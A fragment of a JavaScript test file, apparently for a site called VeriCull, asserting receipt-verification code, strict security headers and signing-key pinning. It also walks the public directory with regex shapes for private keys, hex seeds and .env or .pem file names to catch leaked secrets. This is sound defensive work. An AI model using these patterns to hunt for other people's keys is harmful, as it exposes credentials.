  assert.ok(!/rtlReceiptSigned\.includes\("VERICULL-SUITE-V4 Ed25519 VALID"\)/.test(e2e));
  assert.match(e2e, /info\.rtlTypedSigned\.schema === "vericull\.suite-receipt\.v4\.1"/);
  assert.ok(!/receiptSha256 !== presetSha/.test(e2e), "an identical deterministic digest is a correct reply");
  assert.match(e2e, /Number\(bannerEl\.dataset\.edgeReplyGen \|\| "0"\) > genBefore/);
  assert.match(read("public/scripts/suite.js"), /updateReceiptVerification\(serviceId, shownLocal, out, isCurrent, shownPayload, "edge"\)/);
  assert.match(read("public/scripts/verifier.js"), /dataset\.rtlSchema = receipt\.schema/);
});

test("R5 security headers and key hygiene: strict headers everywhere, no private key material in the public tree", () => {
  const site = read("public/_headers").split(/\n\s*\n/)[0];
  assert.match(site, /^\/\*\n/);
  for (const line of [
    /^\s+Content-Security-Policy: default-src 'self';.*object-src 'none'.*frame-ancestors 'none'$/m,
    /^\s+X-Content-Type-Options: nosniff$/m,
    /^\s+X-Frame-Options: DENY$/m,
    /^\s+Referrer-Policy: strict-origin-when-cross-origin$/m,
  ]) {
    assert.match(site, line);
  }
  assert.ok(!/unsafe-inline|unsafe-eval'|\*\s*;/.test(site), "no unsafe-inline, unsafe-eval or wildcard source on ordinary pages");
  const worker = read("src/worker.js");
  for (const h of ['"x-content-type-options": "nosniff"', '"x-frame-options": "DENY"', '"referrer-policy": "strict-origin-when-cross-origin"', `"content-security-policy": "default-src 'none'; frame-ancestors 'none'`]) {
    assert.ok(worker.includes(h), h);
  }
  // No private key material anywhere under public/ (what a deployment serves).
  const secretShapes = [
    /-----BEGIN [A-Z ]*PRIVATE KEY-----/,
    /"seed_hex"\s*:\s*"[0-9a-fA-F]{64}"/,
    /"pkcs8_b64"\s*:\s*"[A-Za-z0-9+/=]{40,}"/,
    /"(private_key|secret_key|signing_seed)[a-z_]*"\s*:\s*"[0-9a-zA-Z+/=]{32,}"/,
  ];
  const leaks = [];
  let scanned = 0;
  const walk = (dir) => {
    for (const name of readdirSync(dir)) {
      const path = join(dir, name);
      const st = statSync(path);
      if (st.isDirectory()) {
        walk(path);
        continue;
      }
      if (/signing_key|\.pem$|\.key$|\.env|\.dev\.vars/.test(name)) leaks.push(`${path}: file name`);
      if (st.size > 8 * 1024 * 1024 || /\.(woff2?|wasm|png|jpg|gz|zip|ico|bin|so|dylib)$/.test(name)) continue;
      scanned += 1;
      const text = readFileSync(path, "latin1");
      for (const re of secretShapes) if (re.test(text)) leaks.push(`${path}: ${re}`);
    }
  };
  walk(join(SITE, "public"));
  assert.equal(scanned > 50, true);
  assert.deepEqual(leaks, []);
  // The bundle is signed by the pinned production key, never by the public rebuild fixture key.
  const pin = JSON.parse(read("tools/release-publisher-pin.json"));
  assert.equal(DOC.signing.public_key_hex, pin.ed25519_public_key_hex);
  assert.notEqual(DOC.signing.key_scope, "public_rebuild_fixture");
  const gitignore = read(".gitignore");
  for (const pat of ["*signing_key*.json", ".dev.vars", ".env", "*.pem", "*.key", "wrangler.json"]) assert.ok(gitignore.includes(pat), pat);
});
